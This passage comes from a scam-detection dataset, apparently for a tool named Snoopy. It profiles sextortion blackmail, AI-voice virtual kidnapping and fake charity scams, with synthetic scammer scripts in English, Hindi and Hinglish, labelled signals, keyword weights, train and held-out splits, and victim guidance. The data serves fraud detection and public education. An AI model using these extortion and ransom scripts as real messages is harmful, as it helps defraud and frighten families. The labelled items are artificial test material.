      { stage_no: 0, lang: 'en', channel: 'whatsapp', source_type: 'user_report', split: 'dev', text: 'I answered an unknown WhatsApp video call and someone recorded my face alongside an explicit clip, then threatened to send it to my family unless I kept paying Rs. 50,000 installments.', signals: ['fear_threat', 'data_theft_threat', 'escalation_chain'], next: 'Demands increase indefinitely unless the victim blocks and reports.', interv: 'Stop paying immediately, preserve chat logs, and report on 1930 and StopNCII.org.' },
      { stage_no: 3, lang: 'hinglish', channel: 'whatsapp', source_type: 'scammer_message', split: 'train', text: 'Tumhari video call record ho gayi hai aur mere paas tumhare saare Instagram followers ki list hai. 20 minute mein Rs. 35,000 bhejo 98xxxxxx12 pe warna sabko bhej dunga.', signals: ['fear_threat', 'data_theft_threat', 'deadline'], next: 'Paise bhejne par delete fee ya Crime Branch ka call aayega.', interv: 'Bilkul paise mat bhejein; account block karein, privacy lock karein aur 1930 pe report karein.' },
      { stage_no: 4, lang: 'hinglish', channel: 'phone_call', source_type: 'scammer_call_script', split: 'held_out_synthetic', text: 'Main Delhi Cyber Crime Branch se bol raha hoon. Aapka video YouTube pe upload hone ja raha hai. File delete karwane ke liye abhi Rs. 25,000 server charge jama karo warna FIR hogi.', signals: ['authority_impersonation', 'fear_threat', 'escalation_chain'], next: 'Ek aur payment ke baad naya officer ban ke phir dhamki di jayegi.', interv: 'Yeh nakli police call hai; phone kaat dein aur asli cybercrime.gov.in par report karein.' },
      { stage_no: 3, lang: 'hi', channel: 'whatsapp', source_type: 'scammer_message', split: 'train', text: 'मैंने तुम्हारी वीडियो कॉल रिकॉर्ड कर ली है और तुम्हारे फेसबुक दोस्तों की पूरी लिस्ट मेरे पास है। अगर इज्जत बचानी है तो 30 मिनट में Rs. 30,000 भेजो, वरना सबको भेज दूंगा।', signals: ['fear_threat', 'data_theft_threat', 'deadline'], next: 'रकम देने के बाद भी वीडियो डिलीट नहीं होगा और नई मांगें आएंगी।', interv: 'एक भी रुपया न भेजें; तुरंत नंबर ब्लॉक करें और 1930 पर सहायता लें।' },
      { stage_no: 4, lang: 'hi', channel: 'phone_call', source_type: 'scammer_call_script', split: 'held_out_synthetic', text: 'मैं क्राइम ब्रांच से इंस्पेक्टर बोल रहा हूं। आपके खिलाफ अश्लील वीडियो की शिकायत आई है, मामला रफा-दफा करने के लिए अभी Rs. 50,000 जमा करें वरना पुलिस घर पहुंचेगी।', signals: ['authority_impersonation', 'fear_threat', 'stay_on_line'], next: 'डर दिखाकर लगातार बड़ी रकम वसूली जाएगी।', interv: 'असली पुलिस कभी फोन पर पैसे लेकर केस बंद नहीं करती; तुरंत कॉल काटें और 1930 पर कॉल करें।' },
      { stage_no: 0, lang: 'hi', channel: 'whatsapp', source_type: 'user_report', split: 'train', text: 'अनजान व्हाट्सएप वीडियो कॉल के बाद उन्होंने स्क्रीन रिकॉर्डिंग दिखाकर Rs. 50,000 मांगे। डर से मैंने पैसे भेजे, लेकिन वे क्राइम ब्रांच के नाम से फिर धमकी देने लगे।', signals: ['fear_threat', 'authority_impersonation', 'escalation_chain'], next: 'ब्लैकमेल तभी रुकता है जब भुगतान बंद करके कानूनी रिपोर्ट की जाए।', interv: 'सभी चैट स्क्रीनशॉट और लेनदेन विवरण सहेजें तथा 1930 व cybercrime.gov.in पर रिपोर्ट करें।' },
      { stage_no: 2, lang: 'en', channel: 'whatsapp', source_type: 'scammer_message', split: 'train', text: 'Hey, I am coming on video right now—turn on your camera too so I can see you for 1 minute, I am shy to speak on normal call!', signals: ['off_platform_move', 'stolen_photos'], next: 'Scammer records the victim’s face beside an explicit pre-recorded video.', interv: 'Cover your camera or refuse unexpected video calls from strangers.' },
      { stage_no: 5, lang: 'hinglish', channel: 'whatsapp', source_type: 'scammer_message', split: 'train', text: 'Tune pehle Rs. 50,000 bheja par ab hamara second partner tere office HR ko video bhej raha hai. Rs. 60,000 aaj bhej warna sabko link mil jayega.', signals: ['escalation_chain', 'fear_threat', 'data_theft_threat'], next: 'Re-victimization continues endlessly if victim keeps paying.', interv: 'Block immediately, stop all payments, and file a report on 1930 and StopNCII.org.' }
    ],
    warning: {
      en: 'This closely matches a Sextortion / Intimate-Video Blackmail pattern, often followed by fake Crime Branch calls. Snoopy flags pattern risk rather than certainty, but paying extortionists never stops the threats. Do not pay, lock your social privacy, and report safely.',
      hinglish: 'Yeh message ya call Sextortion Blackmail pattern se milta-julta lag raha hai, jisme baad mein nakli Crime Branch calls bhi aate hain. Paise dene se blackmail kabhi rukta nahi hai. Bilkul pay na karein, account lock karein aur 1930 par report karein.',
      hi: 'यह संदेश या कॉल सेक्सटॉर्शन ब्लैकमेल के पैटर्न जैसा है, जिसमें बाद में नकली क्राइम ब्रांच कॉल भी किए जाते हैं। पैसे देने से ब्लैकमेलिंग कभी नहीं रुकती। कृपया भुगतान न करें, सोशल मीडिया प्राइवेसी लॉक करें और 1930 पर रिपोर्ट करें।'
    },
    preventive_actions: [
      'Never answer unexpected video calls from unknown numbers; lock down Facebook/Instagram friend lists.',
      'Never pay blackmailers or fake Crime Branch callers—paying leads to endless repeat demands.',
      'Use StopNCII.org if intimate imagery exists to block redistribution across participating platforms.'
    ],
    recovery: [
      'Cease all payments and block the extortionist across every platform; deactivate or set social accounts to private temporarily.',
      'Preserve screenshots of threats, caller IDs, fake video-call numbers, and UPI IDs.'
    ],
    reporting: [
      'Call National Cyber Crime Helpline 1930 or file confidentially at cybercrime.gov.in.',
      'Report extortion accounts directly inside WhatsApp/Instagram/Telegram.'
    ],
    extra_cross_refs: [
      { scam_id: 10, relation: 'shared_pretext' },
      { scam_id: 42, relation: 'impersonation_sibling' },
      { scam_id: 61, relation: 'escalation_neighbor' }
    ],
    likely_next: [7, 40, 42],
    extra_sources: []
  },

  27: {
    aliases: ['AI Voice Child Kidnapping Ransom', 'E-Kidnapping Scam', 'Fake Police Custody Ransom Call', 'वर्चुअल किडनैपिंग / नकली अपहरण फिरौती'],
    category: 'extortion_virtual_kidnapping',
    taxonomy: { domain: 'impersonation', vector: 'voice_call', fraud_type: 'ai_voice_fake_abduction_extortion', impersonated_entity_type: 'police_cbi' },
    risk_level: 'critical',
    severity: { financial_impact: 'critical', identity_risk: 'medium', urgency_pressure: 'critical', target_vulnerability: ['parents', 'elderly_relatives', 'families_with_students'] },
    profile: {
      what_it_is: 'Scammers harvest a child’s or relative’s name, school routine, and voice sample from social media, then call parents claiming the child has been kidnapped or arrested. Using crying audio or AI-cloned pleading voices and altered proof-of-life photos, they forbid calling anyone and demand immediate UPI ransom.',
      summary: 'Callers play AI-cloned crying voices or send altered photos claiming a child was kidnapped or detained, forcing isolated parents to pay instant ransom.',
      boundaries: {
        includes: ['Fake abduction or arrest ransom calls using crying/AI-cloned relative voices', 'Altered proof-of-life photos sent on WhatsApp', 'Strict stay-on-the-line isolation tactics preventing verification'],
        excludes: ['Generic fake-police narcotics parcel digital arrest targeting the victim themselves (#7)', 'Pure AI family emergency without abduction pretext (#13)'],
        closest_confusable_scam_ids: [7, 13, 15]
      },
      how_it_unfolds: 'After collecting school and family details online, scammers call from a WhatsApp or international number while the child is in class or commuting. They play a frantic AI-cloned voice screaming for help, order the parent not to hang up or call the child/police, send a staged photo, and demand Rs. 1–5 lakh within the hour while the child is actually completely safe.',
      updated_variants: ['AI voice-cloning of teenagers from Instagram Reels', 'Fake police-custody variant claiming son/daughter was caught in a raid', 'WhatsApp text-only virtual kidnapping with edited proof-of-life images'],
      how_it_was_exposed: 'Warned against by Goa Police ("e-kidnappers"), Times of India Ahmedabad (AI voice clone ₹5 lakh ransom case), FBI 2025 alert on altered proof-of-life media, and NIH advisories.',
      actor_profile: 'Extortion callers exploiting OSINT from family social profiles and real-time voice synthesis.',
      typical_targets: ['parents_of_school_and_college_students', 'grandparents'],
      typical_channels: ['phone_call', 'whatsapp'],
      scammer_goal: 'Immediate panic-driven ransom transfer before family verification',
      what_they_steal: ['ransom_upi_and_bank_transfers'],
      artifacts_requested: ['ransom_payment', 'line_isolation']
    },
    tactic_tags: ['fear_threat', 'urgency', 'stay_on_line', 'secrecy', 'deadline', 'emotional_manipulation', 'authority_impersonation', 'stolen_photos'],
    psychological_triggers: ['parental_panic', 'shock_paralysis', 'isolation', 'urgency'],
    keywords_hinglish: ['bachcha kidnap ho gaya', 'paise bhejo police ko mat batana', 'rone ki awaaz ai voice', 'school confirm kiye bina', 'call mat kaatna', 'ransom maang rahe hain'],
    keywords_hi: ['बच्चे के अपहरण की झूठी कॉल', 'बच्चे की रोती हुई एआई आवाज', 'तुरंत फिरौती मांगी', 'पुलिस को न बताने की धमकी', 'कॉल काटने से मना करना', 'स्कूल में बच्चा सुरक्षित मिला'],
    weighted_keywords: [
      { term: 'your son is with us', lang: 'en', weight: 0.94 },
      { term: 'keep this call connected', lang: 'en', weight: 0.92 },
      { term: 'proof of life', lang: 'en', weight: 0.90 },
      { term: 'police ko bataya toh maar denge', lang: 'hinglish', weight: 0.94 },
      { term: 'bachche ki rone ki awaaz', lang: 'hinglish', weight: 0.90 },
      { term: 'पुलिस को बताया तो नुकसान होगा', lang: 'hi', weight: 0.94 },
      { term: 'एक घंटे में फिरौती भेजें', lang: 'hi', weight: 0.92 }
    ],
    benign_lookalikes: [
      'A real school or police emergency where officials identify themselves verifiably, welcome direct callback to the official school landline or local police station, and never demand personal UPI ransom.'
    ],
    hi_user_reports: [
      'मुझे कॉल आया कि मेरी बेटी का अपहरण हो गया है और फोन पर बिल्कुल मेरे बच्चे जैसी रोने की आवाज आ रही थी। उन्होंने पुलिस को बताए बिना तुरंत Rs. 5,00,000 भेजने को कहा।',
      'डर में पैसे भेजने के बाद पता चला कि बच्चा सुरक्षित स्कूल की क्लास में था और वह आवाज एआई से बनाई गई थी।'
    ],
    stage_extras: [
      { phase: 'lure', phrase: '[Harvests child’s name, school uniform, and short voice clip from public social reels]', cues: ['data_harvest', 'stolen_photos'], intervention: 'Keep family and student social accounts private and avoid posting school schedules publicly.', risk: 'low' },
      { phase: 'pretext_setup', phrase: 'Listen carefully! Your son is in our custody—listen to him crying right now!', cues: ['fear_threat', 'emotional_manipulation'], intervention: 'Stay calm; AI voice cloning can mimic a crying child within seconds.', risk: 'critical' },
      { phase: 'extraction', phrase: 'Do not hang up and do not call his phone or the police, or we will hurt him!', cues: ['stay_on_line', 'secrecy', 'deadline'], intervention: 'Use a second phone or mute the call to immediately verify with the school, hostel, or child directly.', risk: 'critical' },
      { phase: 'escalation', phrase: 'Send Rs. 5,00,000 to 98xxxxxx12 right now; see this WhatsApp photo, last 10 minutes!', cues: ['payment_request', 'fake_document', 'urgency'], intervention: 'Never transfer ransom before independently confirming your family member’s whereabouts.', risk: 'critical' },
      { phase: 'drain_and_exit', phrase: 'Transfer confirmed—now send Rs. 1,00,000 more for transport (caller switches off phone).', cues: ['escalation_chain'], intervention: 'Call 112 / 1930 immediately if uncertain, preserve caller numbers and audio/photos.', risk: 'critical' }
    ],
    repaired_samples: [
      { stage_no: 2, source_type: 'scammer_call_script', text: 'Listen carefully. Your son is with us. Arrange Rs. 5,00,000 in one hour. Do not call the police or we will hurt him. Keep this call connected and do not try to call his phone.', signals: ['fear_threat', 'stay_on_line', 'secrecy', 'deadline'], next: 'Caller sends an altered WhatsApp image or plays cloned crying audio to block verification.', interv: 'Keep calm; immediately verify your son’s safety via the school office or a second phone.' },
      { stage_no: 4, source_type: 'scammer_message', text: 'Proof photo attached. If you want him alive, send Rs. 3,00,000 to UPI 98xxxxxx12 immediately. No police, no questions. We will release him only after the money is received.', signals: ['fear_threat', 'payment_request', 'secrecy'], next: 'After one payment, caller demands transport money before disconnecting.', interv: 'Do not transfer money; contact your family member, school, and dial 112 / 1930.' },
      { stage_no: 3, source_type: 'scammer_call_script', text: 'Mummy, please save me, they are beating me! Please pay Rs. 2,50,000 right now, they are threatening to cut my hand if you call anyone!', signals: ['emotional_manipulation', 'fear_threat', 'urgency'], next: 'Handler takes back the phone and gives UPI/bank details with a 15-minute countdown.', interv: 'Ask a family-only verification question or verify on another line—do not panic-pay.' }
    ],
    extra_samples: [
      { stage_no: 1, lang: 'en', channel: 'phone_call', source_type: 'scammer_call_script', split: 'train', text: 'This is SHO Pratap from Cyber Crime Thana. Your son was picked up with a friend in a drugs case outside college. Keep this quiet and pay Rs. 1,50,000 settlement in 20 minutes or his career is ruined.', signals: ['authority_impersonation', 'secrecy', 'fear_threat'], next: 'Caller forbids calling the college and pushes instant UPI settlement.', interv: 'Verify with your child or college directly and call the real local police station.' },
      { stage_no: 0, lang: 'en', channel: 'phone_call', source_type: 'user_report', split: 'held_out_synthetic', text: 'Someone called playing a crying voice that sounded just like my son, threatened me not to hang up or call school, and demanded Rs. 5,00,000 ransom before we found out he was safely in class.', signals: ['fear_threat', 'stay_on_line', 'emotional_manipulation'], next: 'Scammers switch off SIMs immediately after receiving funds.', interv: 'Report the phone number and beneficiary account immediately to 1930 and local police.' },
      { stage_no: 2, lang: 'hinglish', channel: 'phone_call', source_type: 'scammer_call_script', split: 'train', text: 'Dhyan se suno, tumhara beta hamare kabze mein hai. Agar zinda chahte ho toh 30 minute mein Rs. 4,00,000 arrange karo. Call mat kaatna aur school ya police ko mat batana.', signals: ['fear_threat', 'stay_on_line', 'secrecy', 'deadline'], next: 'WhatsApp par fake photo ya AI crying note bheja jayega.', interv: 'Doosre phone se turant bachche ya school ko call karke verify karein, paise mat bhejein.' },
      { stage_no: 4, lang: 'hinglish', channel: 'whatsapp', source_type: 'scammer_message', split: 'dev', text: 'Photo dekh lo, abhi bhi time hai. Turant Rs. 2,00,000 UPI 98xxxxxx12 par bhejo warna hum kuch bhi kar sakte hain. Kisi se baat mat karna.', signals: ['fear_threat', 'payment_request', 'secrecy'], next: 'Paise jaate hi number band ho jayega.', interv: 'Ghabrayein nahi; pehle parivar aur school se confirm karein aur 112/1930 par call karein.' },
      { stage_no: 2, lang: 'hi', channel: 'phone_call', source_type: 'scammer_call_script', split: 'train', text: 'ध्यान से सुनो, तुम्हारा बेटा हमारे पास है। एक घंटे में Rs. 5,00,000 का इंतजाम करो। पुलिस या किसी रिश्तेदार को बताया तो अंजाम बुरा होगा, और कॉल बिल्कुल मत काटना।', signals: ['fear_threat', 'stay_on_line', 'secrecy', 'deadline'], next: 'रोने की नकली आवाज या एडिट की गई फोटो भेजकर तुरंत ट्रांसफर का दबाव बनाया जाएगा।', interv: 'दूसरे फोन से तुरंत बच्चे, स्कूल या परिवार के अन्य सदस्य से संपर्क कर पुष्टि करें।' },
      { stage_no: 3, lang: 'hi', channel: 'whatsapp', source_type: 'scammer_message', split: 'held_out_synthetic', text: 'मम्मी प्लीज मुझे बचा लो, ये लोग मुझे मार रहे हैं! अभी Rs. 3,00,000 भेज दो वरना ये मुझे बहुत नुकसान पहुंचाएंगे, पुलिस को मत बुलाना।', signals: ['emotional_manipulation', 'fear_threat', 'secrecy'], next: 'माता-पिता की घबराहट का फायदा उठाकर तुरंत यूपीआई ट्रांसफर करवाया जाएगा।', interv: 'यह एआई से बनी आवाज हो सकती है; तुरंत स्कूल या बच्चे से दूसरे नंबर पर बात करें।' },
      { stage_no: 0, lang: 'hi', channel: 'phone_call', source_type: 'user_report', split: 'train', text: 'अनजान कॉल पर मेरे बेटे जैसी रोती आवाज सुनाई दी और Rs. 5,00,000 फिरौती मांगी गई। बिना स्कूल से पूछे मैंने पैसे भेज दिए, बाद में पता चला बेटा सुरक्षित क्लास में था।', signals: ['fear_threat', 'emotional_manipulation', 'stay_on_line'], next: 'रकम म्यूल खातों में जाने से पहले तुरंत रिपोर्ट करना जरूरी है।', interv: 'तत्काल 1930 पर कॉल करें, बैंक को सूचित करें और नजदीकी पुलिस थाने में शिकायत दें।' },
      { stage_no: 5, lang: 'en', channel: 'phone_call', source_type: 'scammer_call_script', split: 'train', text: 'We received your Rs. 3,00,000 transfer. Now send Rs. 50,000 more for cab transport and wait 20 minutes without calling anyone—we will drop him near Sector 18.', signals: ['escalation_chain', 'stay_on_line', 'payment_request'], next: 'Caller switches off the SIM once the follow-up transfer is completed.', interv: 'Hang up immediately, verify your child is safe via school/home, and call 112 / 1930.' }
    ],
    warning: {
      en: 'This closely matches a Virtual Kidnapping / Fake Abduction Ransom pattern, which frequently uses AI voice cloning and strict isolation tactics. Snoopy highlights pattern risk rather than certainty, so verify your loved one’s safety on another phone or with their school/workplace before sending any money.',
      hinglish: 'Yeh call ya message Virtual Kidnapping Ransom pattern se milta-julta lag raha hai, jisme aksar AI voice aur dar ka istemal hota hai. Paise bhejne se pehle doosre phone se bachche, school ya office mein turant verify karein.',
      hi: 'यह कॉल या संदेश वर्चुअल किडनैपिंग फिरौती घोटाले जैसा प्रतीत होता है, जिसमें एआई आवाज और घबराहट का इस्तेमाल किया जाता है। किसी भी भुगतान से पहले दूसरे फोन से स्कूल, कार्यालय या परिजन से सुरक्षित होने की पुष्टि अवश्य करें।'
    },
    preventive_actions: [
      'Always call your family member, their school, or workplace on a second phone before reacting to any ransom call.',
      'Set a family code word for real emergencies and keep children’s social-media voice/video clips private.',
      'Never obey "do not hang up" or "do not call police" isolation commands.'
    ],
    recovery: [
      'Confirm the family member is physically safe first, then call your bank immediately to freeze outgoing transfers.',
      'Save caller numbers, WhatsApp media, and payment UTRs.'
    ],
    reporting: [
      'Call Emergency 112 and Cyber Crime Helpline 1930 immediately.',
      'File a complaint at cybercrime.gov.in and your nearest police station.'
    ],
    extra_cross_refs: [
      { scam_id: 13, relation: 'shared_channel_mechanism' },
      { scam_id: 15, relation: 'shared_channel_mechanism' },
      { scam_id: 46, relation: 'shared_channel_mechanism' }
    ],
    likely_next: [7, 13],
    extra_sources: []
  },

  28: {
    aliases: ['Fake PM CARES UPI Scam', 'Fake Flood/Cyclone NGO Donation', 'Fake Ramzan Charity & GST Scam', 'नकली दान और आपदा राहत घोटाला'],
    category: 'impersonation_charity_fraud',
    taxonomy: { domain: 'impersonation', vector: 'whatsapp', fraud_type: 'lookalike_charity_upi_and_apk_scam', impersonated_entity_type: 'govt_tax' },
    risk_level: 'high',
    severity: { financial_impact: 'high', identity_risk: 'medium', urgency_pressure: 'high', target_vulnerability: ['charitable_donors', 'senior_citizens', 'festival_donors'] },
    profile: {
      what_it_is: 'Scammers exploit floods, cyclones, festivals, or national relief funds using stolen crisis photos, lookalike UPI IDs (e.g., Pmcare@sbi vs official PMCARES@SBI), or WhatsApp charity links that install malicious wallets. After a first donation, victims are pulled into follow-up donation groups or pitched fake GST refunds.',
      summary: 'Lookalike disaster/PM CARES UPI IDs and WhatsApp charity links steal donations, push malicious apps, or pivot into fake GST-refund scams.',
      boundaries: {
        includes: ['Lookalike national/disaster relief UPI IDs and QR posters', 'WhatsApp charity appeals asking to forward to 10 friends or install donation apps', 'Charity calls pivoting into fake GST refund or lottery fees'],
        excludes: ['Individual patient medical crowdfunding campaigns on Ketto/Milaap (#29)', 'Generic cashback coupons (#54)'],
        closest_confusable_scam_ids: [29, 34, 72]
      },
      how_it_unfolds: 'During a disaster or religious festival, viral WhatsApp forwards plead for urgent donations with 2x donor matching and 80G tax receipts. The link either leads to a lookalike UPI handle, a fake card-and-OTP checkout, or a malicious donation APK; afterward, scammers solicit repeat medicine funds or pivot to a fake Rs. 4 lakh GST refund pretext.',
      updated_variants: ['Lookalike UPI handles differing by a single letter or case', 'WhatsApp charity link dropping a malicious APK', 'Bundled Ramzan ration donation + fake GST refund call'],
      how_it_was_exposed: 'Exposed by The Hindu (Delhi PM Care lookalike UPI FIR; Bengaluru ₹72,270 Ramzan charity & GST scam), India Today (WhatsApp charity APK ₹1.11 lakh loss), and NITI Aayog NGO Darpan.',
      actor_profile: 'Opportunistic charity fraudsters mimicking national relief funds and unregistered NGOs.',
      typical_targets: ['empathetic_citizens', 'tax_saving_donors', 'whatsapp_forward_readers'],
      typical_channels: ['whatsapp', 'fake_website', 'phone_call', 'qr_code_offline'],
      scammer_goal: 'Diversion of charity donations and secondary malware/fee extraction',
      what_they_steal: ['charity_donations', 'card_otp_data', 'secondary_gst_fees'],
      artifacts_requested: ['upi_donation', 'card_and_otp', 'charity_apk_install']
    },
    tactic_tags: ['emotional_manipulation', 'lookalike_domain', 'brand_impersonation', 'viral_forwarding', 'qr_or_collect_request', 'otp_request', 'escalation_chain', 'stolen_photos'],
    psychological_triggers: ['empathy_compassion', 'urgency', 'moral_guilt', 'tax_benefit_lure'],
    keywords_hinglish: ['flood relief donate karo', 'pmcare lookalike upi', '80g receipt milega', '10 doston ko share karo', 'charity link se app install', 'ngo donation gst refund'],
    keywords_hi: ['नकली आपदा राहत दान', 'मिलता-जुलता यूपीआई आईडी', 'हर रुपये पर डबल मैचिंग', 'व्हाट्सएप दान लिंक एपीके', '80G रसीद का झांसा', 'चैरिटी के बाद जीएसटी रिफंड'],
    weighted_keywords: [
      { term: 'every rupee will be matched', lang: 'en', weight: 0.85 },
      { term: '80g receipt', lang: 'en', weight: 0.78 },
      { term: 'share with 10 friends', lang: 'en', weight: 0.84 },
      { term: 'flood relief upi pe bhejo', lang: 'hinglish', weight: 0.84 },
      { term: 'charity link click karke paisa kata', lang: 'hinglish', weight: 0.90 },
      { term: 'बाढ़ राहत के लिए दान लिंक', lang: 'hi', weight: 0.86 },
      { term: 'मिलता-जुलता पीएम केयर्स यूपीआई', lang: 'hi', weight: 0.92 }
    ],
    benign_lookalikes: [
      'Donations made directly on verified .gov.in relief portals or NGOs checked against NITI Aayog NGO Darpan (ngodarpan[.]gov[.]in) without card OTP tricks or viral chain-sharing prompts.'
    ],
    hi_user_reports: [
      'व्हाट्सएप पर बाढ़ पीड़ितों की मदद के नाम पर एक दान लिंक और मिलती-जुलती यूपीआई आईडी मिली, जिस पर मैंने Rs. 5,000 भेजे और बाद में उन्होंने और पैसे मांगने शुरू कर दिए।',
      'एनजीओ दान के बाद उन्होंने मुझे Rs. 4 लाख जीएसटी रिफंड मिलने की बात कहकर प्रोसेसिंग फीस के नाम पर Rs. 72,000 ठग लिए।'
    ],
    stage_extras: [
      { phase: 'lure', phrase: 'URGENT: 200 families stranded in floods—donate today, every rupee matched 2x! Share with 10 friends.', cues: ['emotional_manipulation', 'viral_forwarding', 'urgency'], intervention: 'Do not donate via viral forwards before checking the NGO on ngodarpan.gov.in.', risk: 'medium' },
      { phase: 'trust_building', phrase: 'Donate directly to Pmcare@sbi or our registered NGO portal hxxps://relief-trust-80g[.]example/donate.', cues: ['brand_impersonation', 'lookalike_domain', 'stolen_photos'], intervention: 'Inspect every letter of the UPI ID and domain; scammers alter single characters.', risk: 'high' },
      { phase: 'extraction', phrase: 'Enter your debit card details and OTP on our portal to claim instant 80G tax receipt.', cues: ['otp_request', 'qr_or_collect_request', 'credential_harvest'], intervention: 'Never enter card CVV/OTP on a WhatsApp-linked donation page or install a charity APK.', risk: 'critical' },
      { phase: 'escalation', phrase: 'Thank you for donating! Also a Rs. 4,00,000 GST refund is pending in your name—pay processing fee to release.', cues: ['escalation_chain', 'advance_fee'], intervention: 'Treat any charity call switching into GST refunds or lottery prizes as a clear scam.', risk: 'critical' },
      { phase: 'drain_and_exit', phrase: 'No 80G receipt arrives; donation UPI ID and WhatsApp group vanish.', cues: ['fake_receipt'], intervention: 'Report the lookalike UPI ID and link to your bank and 1930.', risk: 'high' }
    ],
    repaired_samples: [
      { stage_no: 1, source_type: 'scammer_message', text: 'URGENT: 200 families affected by floods in Assam. Donate Rs. 2,500 via UPI 98xxxxxx12 or scan hxxps://flood-relief-qr[.]example/pay. Every rupee will be matched by a donor. Share with 10 friends and help us reach the goal.', signals: ['emotional_manipulation', 'viral_forwarding', 'link_click'], next: 'Donors are added to a group demanding recurring medicine or transport donations.', interv: 'Verify the charity directly on NGO Darpan or official state relief portals.' },
      { stage_no: 3, source_type: 'scammer_message', text: 'PM Relief Fund Support - Donate now at hxxps://pm-relief-donate[.]example/80g. Enter your card details and OTP to receive an instant 80G tax receipt. Your contribution will be matched 2x for the next one hour.', signals: ['brand_impersonation', 'lookalike_domain', 'otp_request', 'urgency'], next: 'Captured card details and OTP are used to drain the donor’s account.', interv: 'Verify official fund handles on pmcares.gov.in; never enter OTPs on unknown links.' },
      { stage_no: 4, source_type: 'scammer_call_script', text: 'Sir, we are from an NGO distributing ration for Ramzan. You can donate Rs. 5,000 in your name. Also, a GST refund of Rs. 4,00,000 is pending in your name; pay the Rs. 12,000 processing fee and we will release it today.', signals: ['emotional_manipulation', 'escalation_chain', 'advance_fee'], next: 'Caller extracts multiple UPI transfers under fake GST clearance excuses.', interv: 'Hang up immediately; genuine charities never bundle GST refunds or processing fees.' }
    ],
    extra_samples: [
      { stage_no: 2, lang: 'en', channel: 'whatsapp', source_type: 'scammer_message', split: 'train', text: 'Official Flood Relief Drive: Send your contribution directly to Pmcare@sbi or install our donor tracker app at hxxps://ngo-relief-app[.]example/track.apk for live updates and 80G certificates.', signals: ['brand_impersonation', 'apk_install', 'qr_or_collect_request'], next: 'Installing the APK compromises banking apps and OTPs.', interv: 'Check exact official UPI spelling and never install APKs from donation messages.' },
      { stage_no: 0, lang: 'en', channel: 'whatsapp', source_type: 'user_report', split: 'held_out_synthetic', text: 'I clicked a WhatsApp charity donation link that looked like a relief trust, installed their app to get a receipt, and lost Rs. 1,11,000 from my account.', signals: ['emotional_manipulation', 'apk_install', 'brand_impersonation'], next: 'Device stays exposed until the APK is uninstalled and accounts frozen.', interv: 'Uninstall the APK immediately, freeze bank accounts, and report on 1930.' },
      { stage_no: 1, lang: 'hinglish', channel: 'whatsapp', source_type: 'scammer_message', split: 'train', text: 'Baadh peedit parivaron ki madad karein! Aaj Rs. 1,100 donate karne par 2x match aur 80G receipt milegi. UPI 98xxxxxx12 ya link hxxps://relief-seva[.]example/pay pe bhejein aur 10 logon ko forward karein.', signals: ['emotional_manipulation', 'viral_forwarding', 'link_click'], next: 'Donate karne ke baad aur paise ya GST refund ka lalach diya jayega.', interv: 'Viral WhatsApp forward pe donate karne se pehle NGO Darpan par verify karein.' },
      { stage_no: 4, lang: 'hinglish', channel: 'phone_call', source_type: 'scammer_call_script', split: 'dev', text: 'Sir aapne jo charity mein Rs. 5,000 diye the uske saath aapka Rs. 4,00,000 ka GST refund clear hua hai. Bas Rs. 15,000 processing fee bhej dein, shaam tak paisa aa jayega.', signals: ['escalation_chain', 'advance_fee', 'urgency'], next: 'Har transfer ke baad ek nayi clearance fee maangi jayegi.', interv: 'Charity ke saath GST refund ki baat bilkul nakli hoti hai, koi fee na bhejein.' },
      { stage_no: 2, lang: 'hi', channel: 'whatsapp', source_type: 'scammer_message', split: 'train', text: 'आपदा राहत कोष में तुरंत मदद करें! हर रुपये पर डबल मैचिंग और 80G रसीद मिलेगी। अभी लिंक hxxps://madad-relief[.]example/donate पर जाएं या UPI 98xxxxxx12 पर भेजें।', signals: ['emotional_manipulation', 'link_click', 'brand_impersonation'], next: 'नकली साइट से कार्ड विवरण चोरी या दोबारा पैसे की मांग की जाएगी।', interv: 'दान करने से पहले संस्था का पंजीकरण ngodarpan.gov.in पर अवश्य जांचें।' },
      { stage_no: 3, lang: 'hi', channel: 'fake_website', source_type: 'scammer_message', split: 'held_out_synthetic', text: 'पीएम राहत सहायता पोर्टल: टैक्स छूट वाली रसीद पाने के लिए अभी अपना कार्ड नंबर और OTP दर्ज करें। यह ऑफर केवल अगले 1 घंटे के लिए है।', signals: ['brand_impersonation', 'otp_request', 'deadline'], next: 'कार्ड और ओटीपी डालते ही बैंक खाते से अनधिकृत निकासी हो जाएगी।', interv: 'दान के लिए कभी कार्ड पिन या ओटीपी साझा न करें; केवल आधिकारिक .gov.in साइट उपयोग करें।' },
      { stage_no: 0, lang: 'hi', channel: 'whatsapp', source_type: 'user_report', split: 'train', text: 'रमजान राशन दान के नाम पर मैंने Rs. 5,000 दिए, फिर उन्होंने Rs. 4 लाख जीएसटी रिफंड का झांसा देकर मुझसे Rs. 72,000 यूपीआई से ठग लिए।', signals: ['emotional_manipulation', 'escalation_chain', 'advance_fee'], next: 'तत्काल बैंक विवाद और साइबर रिपोर्ट दर्ज कराना जरूरी है।', interv: 'सभी यूपीआई ट्रांजेक्शन आईडी के साथ 1930 और cybercrime.gov.in पर शिकायत दर्ज करें।' },
      { stage_no: 5, lang: 'en', channel: 'whatsapp', source_type: 'scammer_message', split: 'train', text: 'Relief drive closed. Your 80G tax receipt at hxxps://relief-receipt[.]example/80g could not be generated; call our new helpline 98xxxxxx45 for manual clearance.', signals: ['fake_receipt', 'lookalike_domain'], next: 'Old UPI handle is deactivated and victims are pushed to a new fee loop.', interv: 'Do not call new numbers or pay clearance charges; report on 1930.' }
    ],
    warning: {
      en: 'This closely matches a Fake Charity / Disaster-Relief Donation Scam pattern. Snoopy highlights pattern risk rather than certainty, but lookalike UPI handles, card-OTP donation forms, and bundled GST-refund promises are common fraud markers. Verify charities on ngodarpan.gov.in.',
      hinglish: 'Yeh message ya call Fake Charity Donation Scam pattern se milta-julta lag raha hai. Lookalike UPI IDs, OTP maangne wale donation pages aur charity ke saath GST refund ka jhansa fraud ki nishani hai. Donation se pehle ngodarpan.gov.in par check karein.',
      hi: 'यह संदेश या कॉल नकली दान और आपदा राहत घोटाले के पैटर्न जैसा है। मिलती-जुलती यूपीआई आईडी, ओटीपी मांगने वाले दान पेज और दान के साथ जीएसटी रिफंड का लालच धोखाधड़ी के संकेत हैं। कृपया ngodarpan.gov.in पर संस्था की जांच करें।'
    },
    preventive_actions: [
      'Verify NGOs on NITI Aayog NGO Darpan (ngodarpan.gov.in) and official relief funds on .gov.in portals.',
      'Check every character of a charity UPI ID before paying.',
      'Never install APKs from donation forwards or pay fees for bundled GST refunds.'
    ],
    recovery: [
      'Uninstall any app downloaded from a charity link and contact your bank immediately to freeze cards/UPI.',
